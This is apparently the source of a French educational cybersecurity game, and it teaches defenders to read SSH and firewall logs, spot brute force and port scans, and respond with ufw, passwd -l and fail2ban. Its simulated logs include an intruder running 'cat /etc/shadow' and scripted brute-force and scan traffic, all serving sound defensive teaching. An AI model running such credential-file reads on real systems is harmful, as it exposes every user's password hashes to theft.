import type { Mission, World } from '../engine/mission'
import type { Machine } from '../engine/machine'
import { accountsOf, allowed, banned, isOn, jail, knows, limitOf, openPorts, passing, passwordAllowed, processes, readRoot, setPassword, trusts, type Proc } from '../engine/host'
import { sha256 } from '../engine/crypto'
import { request } from '../engine/http'
import { isIp } from '../engine/network'
import { act, demo, find, has, onServer, pick, put, rules, server, shown, user, withKey, type Setup } from './level'
import { at, auth, AUTH, burst, clock, dice, entered, failed, foes, hourOf, inside, linesOf, ran, top, WEB, web, type Hit, type Shot } from './logs'
import { ipOf, office, SELF } from './office'

/** Blue Team, troisième partie : lire les journaux, reconnaître une attaque, réagir, nettoyer. */
const HOST = 'serveur.quai9.lan'
const SITE = `http://${HOST}`
const STAFF = ['lea', 'nina', 'timo'] as const
const me = (w: World) => ipOf(w, SELF)
const staff = (m: Machine) => STAFF.forEach((name, i) => user(m, name, 1001 + i))
const guarded = (m: Machine) => rules(m, { action: 'allow', port: '22' }, { action: 'allow', port: '80' })
/** Les arrivées normales du matin, dans un ordre propre à la partie. */
const morning = (w: World): Shot[] => {
  const d = dice(w)
  const first = d(0, 2)
  return STAFF.map((name, i) => [at(7, 35 + ((i - first + 3) % 3) * 14, d(0, 59)), entered(name, inside(w, 151 + i), 'publickey')])
}
/** Ta clé ouvre déjà le serveur, et sa nuit est prête. */
const night = (prepare: (m: Machine, w: World) => void): Setup => (m, w) => {
  withKey(m, w)
  onServer(prepare)(m, w)
}
const lockOut = 'La règle est là, mais trop bas : une autre laisse déjà entrer tout le monde.'
const hasRule = (m: Machine, ip: string) => readRoot(m, '/etc/ufw/user.rules').includes(ip)

const firstNight = onServer((m, w) => {
  staff(m)
  const d = dice(w)
  auth(m, ...morning(w), [at(9, 20, 5), failed('admin', me(w))], [at(9, 20, 11), entered('admin', me(w))],
    ...burst(foes(w)[0], at(3, d(5, 50), d(0, 59)), d(14, 28), 'root', 'admin', 'test', 'oracle', 'root', 'ubuntu', 'postgres'))
})
export const journal: Mission = {
  id: 'journal',
  title: 'Le carnet du serveur',
  xp: 110,
  server: true,
  build: (seed) => office(seed),
  setup: firstNight,
  steps: [
    find({
      seat: 'serveur',
      say: 'Un serveur note tout ce qui lui arrive dans des [journaux]. C’est la mémoire du défenseur.',
      goal: 'Lis la fin de celui-ci : `sudo tail -n 5 /var/log/auth.log`. Quel programme a écrit la dernière ligne ?',
      hints: ['Une ligne : la date, la machine, le programme, le message.', 'Il est juste après le mot serveur, avant le crochet.', 'Tape `sudo tail -n 5 /var/log/auth.log` : c’est sshd.'],
      solve: () => [`sudo tail -n 5 ${AUTH}`],
      value: () => ['sshd', 'ssh'],
      wrong: 'Regarde juste après le mot serveur, avant le crochet.',
    }),
    find({
      seat: 'serveur',
      say: 'Accepted : quelqu’un est entré. `grep` garde les lignes qui contiennent un mot.',
      goal: 'Qui s’est connecté en premier ce jour-là ? `sudo grep \'Accepted\' /var/log/auth.log`',
      hints: ['Les lignes sont dans l’ordre : la première est la plus ancienne.', 'Le nom est entre for et from.', 'Lance la commande : le nom est sur la première ligne, après for.'],
      solve: () => [`sudo grep 'Accepted' ${AUTH}`],
      value: (w) => linesOf(server(w), AUTH, 'Accepted')[0]?.match(/for (\S+)/)?.[1] ?? '',
      wrong: 'Première ligne affichée, le mot entre for et from.',
    }),
    find({
      seat: 'serveur',
      say: 'Les échecs disent Failed. Avec -c, grep compte au lieu d’afficher.',
      goal: 'Combien y en a-t-il ? `sudo grep -c \'Failed\' /var/log/auth.log`',
      hints: ['c comme compter.', 'La réponse est un seul nombre.', 'Tape la commande, puis recopie le nombre.'],
      solve: () => [`sudo grep -c 'Failed' ${AUTH}`],
      value: (w) => String(linesOf(server(w), AUTH, 'Failed').length),
      wrong: 'Recopie le nombre affiché par grep -c.',
    }),
    find({
      seat: 'serveur',
      say: 'C’est beaucoup. Et presque tout arrive d’un coup.',
      goal: 'À quelle heure la série commence-t-elle ? Affiche les lignes Failed, sans -c.',
      hints: ['La même commande, sans -c.', 'Ajoute `| head -n 1` pour ne garder que la première.', `Tape \`sudo grep 'Failed' ${AUTH} | head -n 1\` et recopie l’heure.`],
      solve: () => [`sudo grep 'Failed' ${AUTH} | head -n 1`],
      value: (w) => hourOf(linesOf(server(w), AUTH, 'Failed')[0] ?? ''),
      wrong: 'L’heure est au début de la première ligne Failed.',
    }),
    pick({
      say: 'Relis une ligne : `Failed password for invalid user oracle`.',
      goal: 'Que veut dire invalid user ?',
      among: [['Le mot de passe est faux', 'Ça, c’est Failed password. invalid user parle du nom.'], ['Ce compte n’existe pas ici', null], ['Le compte est verrouillé', 'Un compte verrouillé existe encore. Celui-ci n’a jamais existé.']],
      hints: ['C’est le nom qui pose problème, pas le mot de passe.', 'invalid : non valable.', 'Personne ne s’appelle oracle sur ce serveur.'],
    }),
    pick({
      say: 'Un essai toutes les deux secondes, à trois heures du matin, avec des noms au hasard.',
      goal: 'Qui frappe à la porte ?',
      among: [['Quelqu’un qui a oublié son mot de passe', 'Il connaîtrait au moins son nom.'], ['Un robot', null], ['Une panne du serveur', 'Le serveur va bien : il note ce que d’autres lui demandent.']],
      hints: ['Qui tape aussi vite, sans dormir ?', 'Les noms viennent d’une liste.', 'Tout serveur sur Internet en reçoit, dès la première heure.'],
    }),
  ],
  recap: [
    { term: 'auth.log', text: 'qui essaie d’entrer, et qui entre' },
    { term: 'Accepted, Failed', text: 'réussi, raté' },
    { term: 'grep -c', text: 'compte les lignes' },
  ],
  practice: 'sudo grep Failed /var/log/auth.log | tail',
  demos: [demo(1401, () => [
    { say: 'Que s’est-il passé cette nuit ? Je n’y étais pas, mais le serveur l’a noté.', cmd: `sudo tail -n 3 ${AUTH}`, mark: 'Accepted password for admin' },
    { say: 'Une ligne, quatre morceaux. Je les lis toujours dans cet ordre.', table: [['Morceau', 'Exemple'], ['Quand', 'Jan 12 09:20:11'], ['Où', 'serveur'], ['Quel programme', 'sshd'], ['Quoi', 'Accepted password']], front: 'terminal' },
    { say: 'Le fichier est long. grep ne garde que les lignes utiles : ici, une personne.', cmd: `sudo grep 'timo' ${AUTH}`, mark: 'for timo from' },
    { say: 'Timo est entré avec sa clé, depuis le bureau. Rien d’anormal.', mark: 'Accepted publickey' },
    { say: 'Et ce compte-là ? Il n’existe pas ici : quelqu’un devine.', cmd: `sudo grep 'postgres' ${AUTH}`, mark: 'invalid user postgres' },
    { say: 'Avec -c, grep compte. Un journal répond à toutes les questions, si on les pose bien. À toi.', cmd: `sudo grep -c 'postgres' ${AUTH}` },
  ], { seat: 'serveur', setup: firstNight })],
}

const COUNT = `sudo grep 'Failed' ${AUTH} | awk '{print $(NF-3)}'`
const threeRobots: Setup = (m, w) => {
  if (m.device !== 'serveur') return
  staff(m)
  guarded(m)
  const [a, b, c] = foes(w)
  const d = dice(w)
  auth(m, ...morning(w), [at(8, 2, 14), failed('nina', inside(w, 152))],
    ...burst(a, at(3, 12, 4), d(60, 90), 'admin'), ...burst(b, at(3, 12, 41), d(12, 20), 'root', 'test', 'oracle', 'guest'), ...burst(c, at(5, 40, 10), d(3, 6), 'ubuntu'))
}
export const compter: Mission = {
  id: 'compter',
  title: 'Qui frappe à la porte ?',
  xp: 130,
  server: true,
  build: (seed) => office(seed),
  setup: threeRobots,
  steps: [
    act({
      seat: 'serveur',
      say: 'Une centaine d’échecs, plusieurs adresses. À l’œil, impossible : fais compter la machine.',
      goal: `Garde les échecs, puis leur adresse : \`${COUNT}\`.`,
      hints: ['Le | donne le résultat de gauche à la commande de droite.', '$NF est le dernier mot de la ligne. L’adresse est trois mots avant.', `Tape \`${COUNT}\`.`],
      solve: () => [COUNT],
      done: (a, w) => {
        if (!a.cmd.includes('awk') || !a.lines.length) return ''
        if (!isIp(a.lines[0]!.trim())) return 'Ce n’est pas la bonne colonne : l’adresse est en $(NF-3).'
        return a.lines.length === linesOf(server(w), AUTH, 'Failed').length ? null : ''
      },
    }),
    act({
      seat: 'serveur',
      say: 'Une colonne d’adresses. Range les jumelles côte à côte, puis compte chaque groupe.',
      goal: 'Reprends ta commande avec la flèche du haut, et ajoute `| sort | uniq -c`.',
      hints: ['sort met les adresses identiques ensemble.', 'uniq -c les remplace par une seule ligne, avec leur nombre.', `Tape \`${COUNT} | sort | uniq -c\`.`],
      solve: () => [`${COUNT} | sort | uniq -c`],
      done: (a) => {
        const groups = a.lines.map((l) => l.trim().split(/\s+/)).filter(([n = '', ip = '']) => /^\d+$/.test(n) && isIp(ip))
        if (!groups.length) return ''
        return new Set(groups.map(([, ip]) => ip)).size === groups.length ? null : 'La même adresse revient : uniq ne réunit que des lignes voisines. Mets sort avant.'
      },
    }),
    find({
      seat: 'serveur',
      say: 'Reste à mettre le plus gros nombre en haut.',
      goal: 'Ajoute `| sort -rn`. Quelle adresse frappe le plus ?',
      hints: ['n : trier des nombres. r : à l’envers, donc le plus grand d’abord.', 'La réponse est sur la première ligne, après le nombre.', `Tape \`${COUNT} | sort | uniq -c | sort -rn\`.`],
      solve: () => [`${COUNT} | sort | uniq -c | sort -rn`],
      value: (w) => foes(w)[0],
      wrong: (v, w) => (v === inside(w, 152) ? 'Une adresse du bureau, un seul échec : Nina s’est trompée une fois.' : 'La première ligne après le tri : recopie l’adresse, pas le nombre.'),
    }),
    find({
      seat: 'serveur',
      say: 'Que veut-elle ? Dans une ligne d’échec, le compte visé est en `$(NF-5)`.',
      goal: 'Garde les lignes de cette adresse. Quel compte vise-t-elle ?',
      hints: ['grep peut chercher une adresse, comme n’importe quel mot.', 'Le nom est entre for et from.', 'Tape `sudo grep \'<adresse>\' /var/log/auth.log` : c’est admin.'],
      solve: (w) => [`sudo grep '${foes(w)[0]}' ${AUTH} | awk '{print $(NF-5)}' | sort | uniq -c`],
      value: () => 'admin',
      wrong: 'Cherche l’adresse avec grep, puis lis le mot entre for et from.',
    }),
    pick({
      say: 'Un seul compte, et un mot de passe différent à chaque essai.',
      goal: 'Comment s’appelle cette attaque ?',
      among: [['Phishing', 'Le phishing trompe une personne, par mail. Ici, un robot devine.'], ['Force brute', null], ['Déni de service', 'Il veut entrer, pas faire tomber le serveur.']],
      hints: ['Elle ne trompe personne : elle essaie tout.', 'Le contraire de la ruse.', 'Tout essayer jusqu’à trouver : c’est la [force brute].'],
    }),
    act({
      seat: 'serveur',
      say: 'Le pare-feu laisse passer SSH pour tout le monde. Fais une exception pour cette adresse.',
      goal: 'Interdis tout ce qui vient d’elle, avec ufw. Attention à l’ordre des règles.',
      hints: ['La première règle qui correspond décide : la tienne doit être en haut.', 'insert 1 place une règle en tête, deny from vise une adresse.', 'Tape `sudo ufw insert 1 deny from <adresse>`.'],
      solve: (w) => [`sudo ufw insert 1 deny from ${foes(w)[0]}`],
      done: (_, w) => {
        const [foe] = foes(w)
        if (!allowed(server(w), me(w), 22)) return 'Ton propre poste ne passe plus : retire cette règle avec sudo ufw delete 1.'
        return !allowed(server(w), foe, 22) ? null : hasRule(server(w), foe) ? lockOut : ''
      },
    }),
  ],
  recap: [
    { term: '|', text: 'enchaîne les commandes' },
    { term: 'sort | uniq -c | sort -rn', text: 'compte, et met le plus gros en haut' },
    { term: 'Force brute', text: 'tout essayer jusqu’à trouver' },
  ],
  practice: 'sudo grep Failed /var/log/auth.log | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -rn | head',
  demos: [demo(1402, () => [
    { say: 'Même question sur un autre journal : qui visite le site ? L’adresse est en premier.', cmd: `tail -n 4 ${WEB}` },
    { say: 'awk garde une colonne. `$1` est la première, `$NF` la dernière.', cmd: `awk '{print $1}' ${WEB} | tail -n 4` },
    { say: 'Je compte : sort réunit les adresses identiques, uniq -c les compte.', cmd: `awk '{print $1}' ${WEB} | sort | uniq -c` },
    { say: 'Le plus gros en haut, avec sort -rn. Ma réponse est la première ligne.', cmd: `awk '{print $1}' ${WEB} | sort | uniq -c | sort -rn`, mark: '198.51.100.23' },
    { say: 'Que cherche-t-elle ? Je garde ses lignes, et la colonne 7 : la page demandée.', cmd: `grep '198.51.100.23' ${WEB} | awk '{print $7}'`, mark: '/backup.zip' },
    { say: 'Quatre petites commandes, une grande réponse. À toi, avec les connexions.', table: [['Morceau', 'Rôle'], ['grep', 'garder des lignes'], ['awk', 'garder une colonne'], ['sort | uniq -c', 'compter'], ['sort -rn', 'classer']], front: 'terminal' },
  ], { seat: 'serveur' })],
}

const breakIn = night((m, w) => {
  staff(m)
  guarded(m)
  const [a, b] = foes(w)
  const d = dice(w)
  const [start, n] = [at(3, d(2, 40), d(0, 59)), d(24, 58)]
  const inAt = start + n * 2 + 1
  auth(m, ...morning(w).filter(([, text]) => !text.includes('lea')), ...burst(b, at(1, 14, 7), d(8, 16), 'root', 'test', 'guest'), ...burst(a, start, n, 'admin', 'lea', 'root', 'lea'),
    [inAt, entered('lea', a)], [inAt + 48, ran('lea', '/usr/bin/id')], [inAt + 75, ran('lea', '/usr/bin/cat /etc/shadow')], [at(8, 58, 20), failed('admin', me(w))], [at(8, 58, 27), entered('admin', me(w))])
  setPassword(m, 'lea', 'marine')
})
export const estEntre: Mission = {
  id: 'est-entre',
  title: 'Est-il entré ?',
  xp: 140,
  server: true,
  build: (seed) => office(seed),
  setup: breakIn,
  steps: [
    find({
      seat: 'serveur',
      say: 'Des échecs, il y en a chaque nuit. La vraie question : l’un d’eux a-t-il réussi ?',
      goal: 'Affiche les réussites : `sudo grep \'Accepted\' /var/log/auth.log`. Quelle adresse n’est pas du bureau ?',
      hints: ['Le bureau, ce sont les adresses en 192.168.', 'Regarde aussi l’heure : une seule connexion a lieu la nuit.', 'Lance la commande : c’est la première ligne, celle de 3 h du matin.'],
      solve: () => [`sudo grep 'Accepted' ${AUTH}`],
      value: (w) => foes(w)[0],
      wrong: (v) => (v.startsWith('192.168') ? 'Une adresse du bureau, en pleine journée : c’est normal.' : v.startsWith('203.') ? 'Celle-là a échoué toute la nuit. Cherche dans les lignes Accepted.' : 'Dans les lignes Accepted, cherche l’adresse après from.'),
    }),
    find({
      seat: 'serveur',
      say: 'Trois heures du matin, depuis Internet. Ce n’est pas une collègue.',
      goal: 'Quel compte a-t-il ouvert ?',
      hints: ['Relis la même ligne.', 'Le nom est entre for et from.', 'C’est lea.'],
      value: () => ['lea', 'léa'],
      wrong: 'Sur la ligne de cette adresse, le mot entre for et from.',
    }),
    find({
      seat: 'serveur',
      say: 'A-t-il deviné, ou avait-il déjà le mot de passe ? Compte ses essais ratés.',
      goal: 'Combien de lignes contiennent Failed et son adresse ? Enchaîne deux grep.',
      hints: ['Le premier grep garde les échecs, le second garde son adresse.', 'Ajoute -c au second pour compter.', 'Tape `sudo grep \'Failed\' /var/log/auth.log | grep -c \'<adresse>\'`.'],
      solve: (w) => [`sudo grep 'Failed' ${AUTH} | grep -c '${foes(w)[0]}'`],
      value: (w) => String(linesOf(server(w), AUTH, 'Failed', `${foes(w)[0]} `).length),
      wrong: 'Seulement les lignes Failed, et seulement son adresse : deux grep, avec -c sur le dernier.',
    }),
    pick({
      seat: 'serveur',
      say: 'Il a deviné. Le mot de passe de Léa est entre ses mains, et chaque minute compte.',
      goal: 'Que fais-tu en premier ?',
      among: [['Supprimer le compte de Léa', 'Tu perdrais son travail, et les traces de l’intrus.'], ['Verrouiller le compte', null], ['Éteindre le serveur', 'Le site tombe, et la mémoire vive, pleine d’indices, s’efface.']],
      hints: ['Le plus rapide, sans rien détruire.', 'On coupe l’accès, on garde les traces.', 'Verrouiller : personne n’entre plus, et rien n’est perdu.'],
    }),
    act({
      seat: 'serveur',
      say: 'Exact : couper l’accès, garder les preuves.',
      goal: 'Verrouille le compte lea avec `passwd` et sa petite lettre pour lock.',
      hints: ['Tu l’as fait pour un ancien collègue.', 'lock : -l. Et il faut être root.', 'Tape `sudo passwd -l lea`.'],
      solve: () => ['sudo passwd -l lea'],
      done: (_, w) => { const lea = accountsOf(server(w)).find((a) => a.name === 'lea'); return !lea ? 'Le compte a disparu, et ses traces avec. Recommence le niveau.' : lea.hash.startsWith('!') ? null : '' },
    }),
    find({
      seat: 'serveur',
      say: 'Il ne reviendra plus par là. Mais qu’a-t-il fait, une fois dedans ?',
      goal: 'Cherche les lignes de lea. Quel fichier a-t-il lu en root ?',
      hints: ['Chaque sudo est noté aussi, avec sa commande.', 'Cherche COMMAND= à la fin des lignes.', 'Tape `sudo grep \'lea\' /var/log/auth.log | tail -n 3` : c’est /etc/shadow.'],
      solve: () => [`sudo grep 'lea' ${AUTH} | tail -n 3`],
      value: () => ['/etc/shadow', 'shadow', 'etc/shadow'],
      wrong: 'Dans une ligne sudo, après COMMAND= : cat, puis le fichier.',
    }),
    pick({
      say: 'Ce fichier contient les empreintes de tous les mots de passe.',
      goal: 'Qu’en conclus-tu ?',
      among: [['Léa change son mot de passe', 'Il a emporté toutes les empreintes, pas seulement la sienne.'], ['Tout le monde change le sien', null], ['Rien : une empreinte ne se lit pas', 'Souviens-toi de john : un mot de passe faible se retrouve vite.']],
      hints: ['Combien de comptes dans ce fichier ?', 'Chez lui, il a tout son temps pour essayer.', 'Tous les mots de passe sont à changer, aujourd’hui.'],
    }),
  ],
  recap: [
    { term: 'Accepted après Failed', text: 'la ligne qui doit t’inquiéter' },
    { term: 'passwd -l', text: 'coupe l’accès, garde les traces' },
    { term: 'COMMAND=', text: 'ce que quelqu’un a fait en root' },
  ],
  practice: 'last -n 10',
  demos: [demo(1403, (w) => [
    { say: 'Cette adresse a essayé toute la nuit. Est-elle entrée ?', cmd: `sudo grep '${foes(w)[1]}' ${AUTH} | tail -n 3`, mark: 'Failed password' },
    { say: 'Je garde ses lignes, et je cherche une réussite. Rien ne s’affiche : elle est restée dehors.', cmd: `sudo grep '${foes(w)[1]}' ${AUTH} | grep 'Accepted'` },
    { say: '`last` va plus vite : seulement les connexions réussies, la plus récente en haut.', cmd: 'last', mark: 'timo' },
    { say: 'Timo, depuis le bureau, le matin : je compare toujours qui, d’où, et quand.', table: [['Question', 'Timo'], ['Qui ?', 'un vrai compte'], ['D’où ?', 'le bureau'], ['Quand ?', 'le matin']], front: 'terminal' },
    { say: 'Et ce que quelqu’un fait en root est noté aussi, après COMMAND.', cmd: `sudo grep 'COMMAND' ${AUTH} | head -n 1`, mark: 'COMMAND=/usr/bin/id' },
    { say: 'D’où, quand, combien d’essais, et ensuite ? Quatre questions. À toi.' },
  ], { seat: 'serveur', setup: breakIn })],
}

const JAIL = '/etc/fail2ban/jail.local'
const PRISON = `# Ce que fail2ban surveille. Il lit ce fichier au démarrage.
[DEFAULT]
# Une adresse est bannie une heure après 5 échecs en 10 minutes.
bantime = 1h
findtime = 10m
maxretry = 5
# Celles-ci ne sont jamais bannies.
ignoreip = 127.0.0.1/8

[sshd]
enabled = false
`
const clumsy = night((m, w) => {
  staff(m)
  const [a, b, c] = foes(w)
  const d = dice(w)
  auth(m, ...morning(w), ...burst(a, at(2, 41, 3), d(25, 60), 'admin', 'root'), ...burst(b, at(4, 10, 32), d(8, 20), 'root', 'test', 'oracle'), ...burst(c, at(5, 2, 10), 2, 'guest'),
    ...burst(me(w), at(8, 55, 2), 6, 'admin'), [at(8, 56, 30), entered('admin', me(w))])
  put(m, JAIL, PRISON, 'root')
})
export const videur: Mission = {
  id: 'videur',
  title: 'Le videur',
  xp: 150,
  server: true,
  build: (seed) => office(seed),
  setup: clumsy,
  steps: [
    find({
      seat: 'serveur',
      say: 'Compter puis bloquer à la main ? La nuit, personne ne le fera. fail2ban s’en charge.',
      goal: 'Combien de prisons (jail) sont actives ? `sudo fail2ban-client status`',
      hints: ['Une prison, c’est un service surveillé.', 'Lis la ligne Number of jail.', 'Tape `sudo fail2ban-client status` : il y en a 0.'],
      solve: () => ['sudo fail2ban-client status'],
      value: () => ['0', 'zéro', 'zero', 'aucune'],
      wrong: 'Le nombre est après Number of jail.',
    }),
    act({
      seat: 'serveur',
      say: 'Aucune : il dort. Dans son réglage, une ligne enabled vaut false.',
      goal: 'Mets-la à true avec `sudo nano /etc/fail2ban/jail.local`, puis redémarre `fail2ban`.',
      hints: ['La ligne est tout en bas. Ctrl+O enregistre, Ctrl+X quitte.', 'Comme SSH : le fichier n’est lu qu’au démarrage.', 'Change enabled, enregistre, puis tape `sudo systemctl restart fail2ban`.'],
      solve: () => [`sudo nano ${JAIL}`, { path: JAIL, edit: (t) => t.replace('enabled = false', 'enabled = true') }, 'sudo systemctl restart fail2ban'],
      done: (_, w) => {
        const m = server(w)
        if (jail(m).enabled && isOn(m, 'fail2ban')) return null
        return /^\s*enabled\s*=\s*true/m.test(readRoot(m, JAIL)) ? 'Le fichier est bon. Il reste à redémarrer fail2ban pour qu’il le lise.' : ''
      },
    }),
    find({
      seat: 'serveur',
      say: 'Il a relu la nuit, et banni tous ceux qui ont trop échoué.',
      goal: 'Regarde la liste : `sudo fail2ban-client status sshd`. Quelle adresse n’est pas un robot ?',
      hints: ['La liste est sur la dernière ligne, Banned IP list.', 'Les robots viennent d’Internet. Une adresse vient du bureau.', 'C’est celle en 192.168 : ton poste. Tu as raté ton mot de passe ce matin.'],
      solve: () => ['sudo fail2ban-client status sshd'],
      value: (w) => me(w),
      wrong: 'Cherche une adresse du bureau : elles commencent par 192.168.',
    }),
    act({
      seat: 'poste',
      say: 'C’est la tienne ! Six erreurs ce matin, et le videur ne fait pas de sentiment.',
      goal: 'Constate-le depuis ton poste : `ssh admin@serveur.quai9.lan`.',
      hints: ['Retourne à ton poste.', 'La connexion doit être refusée.', `Tape \`ssh admin@${HOST}\`.`],
      solve: () => [`ssh admin@${HOST}`],
      // Adresse déjà épargnée : le refus ne viendra plus, l'essai suffit.
      done: (a, w) => (shown(a, 'Connection refused') || (a.cmd.startsWith('ssh ') && !banned(server(w)).includes(me(w))) ? null : ''),
    }),
    act({
      seat: 'serveur',
      say: 'Dehors, avec les robots. La ligne `ignoreip` liste ceux qu’on ne bannit jamais.',
      goal: 'Ajoutes-y ton adresse, après un espace. Puis redémarre fail2ban.',
      hints: ['Garde 127.0.0.1/8 : c’est le serveur lui-même.', 'La ligne finit par ton adresse, en 192.168.', 'Écris `ignoreip = 127.0.0.1/8 <ton adresse>`, puis redémarre fail2ban.'],
      solve: (w) => [`sudo nano ${JAIL}`, { path: JAIL, edit: (t) => t.replace('ignoreip = 127.0.0.1/8', `ignoreip = 127.0.0.1/8 ${me(w)}`) }, 'sudo systemctl restart fail2ban'],
      done: (a, w) => {
        const [m, [foe]] = [server(w), foes(w)]
        if (banned(m).includes(me(w))) return a.cmd || !readRoot(m, JAIL).includes(me(w)) ? '' : 'Bien écrit. Redémarre fail2ban pour qu’il le lise.'
        return banned(m).includes(foe) ? null : 'Tu passes, mais les robots aussi : garde maxretry à 5 et enabled à true.'
      },
    }),
    pick({
      say: 'Un robot patient fait un essai par heure. fail2ban compte sur dix minutes : il ne voit rien.',
      goal: 'Quelle défense l’arrête quand même ?',
      among: [['Bannir au premier échec', 'Tu bannirais chaque collègue qui se trompe.'], ['Les clés SSH, sans mot de passe', null], ['Changer SSH de port', 'Un nmap le retrouve en une minute.']],
      hints: ['Et s’il n’y avait plus rien à deviner ?', 'Tu l’as déjà fait, au chapitre des accès.', 'Sans mot de passe, la force brute n’a plus rien à essayer.'],
    }),
  ],
  recap: [
    { term: 'fail2ban', text: 'lit le journal, bannit tout seul' },
    { term: 'ignoreip', text: 'pour ne pas s’enfermer dehors' },
    { term: 'maxretry', text: 'le nombre d’échecs permis' },
  ],
  practice: 'sudo apt install fail2ban && sudo fail2ban-client status sshd',
  demos: [demo(1404, () => [
    { say: 'fail2ban lit le journal des connexions. Trop d’échecs : l’adresse est bannie.', cmd: `cat ${JAIL}`, mark: 'maxretry = 5' },
    { say: 'Trois réglages : combien d’échecs, en combien de temps, pour quelle durée.', table: [['Réglage', 'Ici'], ['maxretry', '5 échecs'], ['findtime', 'en 10 minutes'], ['bantime', 'banni 1 heure']], front: 'terminal' },
    { say: 'Je le rends plus sévère : trois échecs suffiront.', cmd: `sudo nano ${JAIL}`, edit: { path: JAIL } },
    { say: 'Je change le nombre, j’active la prison, et Ctrl+O enregistre.', edit: { path: JAIL, content: PRISON.replace('maxretry = 5', 'maxretry = 3').replace('enabled = false', 'enabled = true') } },
    { say: 'Le fichier n’est lu qu’au démarrage.', cmd: 'sudo systemctl restart fail2ban' },
    { say: 'La prison sshd compte les échecs, et garde les adresses bannies sur la dernière ligne.', cmd: 'sudo fail2ban-client status sshd', mark: 'Banned IP list' },
    { say: 'Je relis toujours cette liste : un collègue maladroit peut s’y trouver. À toi.' },
  ], { seat: 'serveur', setup: clumsy })],
}

const VERDICTS = ['Fausse alerte', 'Attaque bloquée', 'Attaque réussie'] as const
const verdict = (right: number, ...why: string[]): [string, string | null][] => VERDICTS.map((v, i) => [v, i === right ? null : why[i < right ? i : i - 1]!])
const UFW = '/var/log/ufw.log'
const PLAN = '/home/admin/planning.txt'
const DOORS = [21, 23, 25, 53, 110, 111, 135, 139, 143, 443, 445, 993, 1433, 1723, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 11211, 27017]
const drops = (w: World, start: number, ip: string, ports: number[]) => ports.map((p, i) => `Jan 12 ${clock(start + i)} serveur kernel: [UFW BLOCK] IN=eth0 OUT= SRC=${ip} DST=${ipOf(w, 'serveur')} LEN=44 PROTO=TCP SPT=${51234 + i} DPT=${p} SYN\n`)
const inbox = night((m, w) => {
  staff(m)
  user(m, 'oda', 1004)
  guarded(m)
  const [a, b, c] = foes(w)
  const d = dice(w)
  auth(m, ...morning(w).filter(([, text]) => !text.includes('timo')), ...burst(inside(w, 153), at(8, 42, 10), 4, 'timo'), [at(8, 42, 31), entered('timo', inside(w, 153))], [at(6, 12, 40), entered('oda', a)], [at(22, 40, 12), entered('nina', '203.0.113.88')])
  put(m, UFW, [...drops(w, at(1, 22), c, [23, 23, 2323]), ...drops(w, at(2, 10), b, DOORS.slice(0, d(15, 24)))].join(''), 'root', 0o640)
  put(m, PLAN, 'Semaine du 12 janvier\nOda  : congé du 8 au 16, sans ordinateur\nNina : au bureau, puis de garde chez elle le 12 au soir\nTimo : au bureau\n')
})
export const alertes: Mission = {
  id: 'alertes',
  title: 'Vraie ou fausse alerte ?',
  xp: 150,
  server: true,
  build: (seed) => office(seed),
  setup: inbox,
  steps: [
    find({
      seat: 'serveur',
      say: 'Trois alertes ce matin. Beaucoup sont fausses : ton travail, c’est de trier.',
      goal: 'Première : que dit la dernière ligne de timo, Failed ou Accepted ? `sudo grep \'timo\' /var/log/auth.log`',
      hints: ['Les lignes sont dans l’ordre du temps.', 'Lis le mot juste après sshd.', 'Tape la commande : la dernière ligne dit Accepted.'],
      table: (w) => [['Alerte 1', ''], ['Quoi', '4 échecs SSH, compte timo'], ['D’où', inside(w, 153)], ['Quand', '08:42']],
      solve: () => [`sudo grep 'timo' ${AUTH}`],
      value: () => ['Accepted'],
      wrong: 'Dans la dernière ligne, le mot juste après sshd.',
    }),
    pick({
      say: 'Depuis son poste, à l’heure d’arrivée, quatre échecs puis une réussite.',
      goal: 'Ton verdict ?',
      miss: 5,
      table: (w) => [['Alerte 1', ''], ['Quoi', '4 échecs SSH, compte timo'], ['D’où', inside(w, 153)], ['Quand', '08:42']],
      among: verdict(0, 'Rien n’a été bloqué : il a fini par entrer. Mais qui est-ce, à ton avis ?', 'Adresse du bureau, heure normale, vrai compte : c’est Timo, mal réveillé.'),
      hints: ['D’où vient-il ? Quand ? Combien d’essais ?', 'Un robot ferait cent essais, pas quatre.', 'Timo a mal tapé son mot de passe : fausse alerte.'],
    }),
    find({
      seat: 'serveur',
      say: 'Le pare-feu a son propre journal. Chaque ligne BLOCK est un paquet jeté, DPT le port visé.',
      goal: 'Deuxième alerte : combien de lignes pour cette adresse, dans `/var/log/ufw.log` ?',
      hints: ['grep -c compte, et l’adresse est dans la fiche.', 'Il faut root pour lire ce journal.', 'Tape `sudo grep -c \'<adresse>\' /var/log/ufw.log`.'],
      table: (w) => [['Alerte 2', ''], ['Quoi', 'paquets jetés'], ['D’où', foes(w)[1]], ['Quand', '02:10']],
      solve: (w) => [`sudo grep '${foes(w)[1]}' ${UFW}`, `sudo grep -c '${foes(w)[1]}' ${UFW}`],
      value: (w) => String(linesOf(server(w), UFW, `${foes(w)[1]} `).length),
      wrong: 'grep -c avec son adresse, sur /var/log/ufw.log.',
    }),
    pick({
      say: 'Une ligne par seconde, chaque fois un autre port : elle essaie toutes les portes. C’est un scan.',
      goal: 'Ton verdict ?',
      miss: 5,
      table: (w) => [['Alerte 2', ''], ['Quoi', 'paquets jetés'], ['D’où', foes(w)[1]], ['Quand', '02:10']],
      among: verdict(1, 'Personne n’essaie vingt ports par erreur. L’intention est mauvaise.', 'Chaque ligne dit BLOCK : rien n’est passé.'),
      hints: ['L’intention est claire. Et le résultat ?', 'Que veut dire BLOCK ?', 'Un vrai scan, arrêté par le pare-feu : attaque bloquée.'],
    }),
    find({
      seat: 'serveur',
      say: 'Troisième alerte. Oda voyage parfois. Avant de juger, on vérifie.',
      goal: 'Que fait Oda le 12 janvier ? `cat ~/planning.txt`',
      hints: ['Cherche sa ligne.', 'Un seul mot suffit.', 'Tape `cat ~/planning.txt` : elle est en congé.'],
      table: (w) => [['Alerte 3', ''], ['Quoi', 'connexion réussie, compte oda'], ['D’où', foes(w)[0]], ['Quand', '06:12']],
      solve: () => ['cat ~/planning.txt'],
      value: () => ['congé', 'en congé', 'conge', 'en conge', 'vacances', 'en vacances', 'congés', 'elle est en congé'],
      wrong: 'Lis la ligne d’Oda : est-elle au travail ?',
    }),
    pick({
      say: 'En congé, sans ordinateur. Pourtant son compte s’est ouvert à 6 h, depuis Internet.',
      goal: 'Ton verdict ?',
      miss: 5,
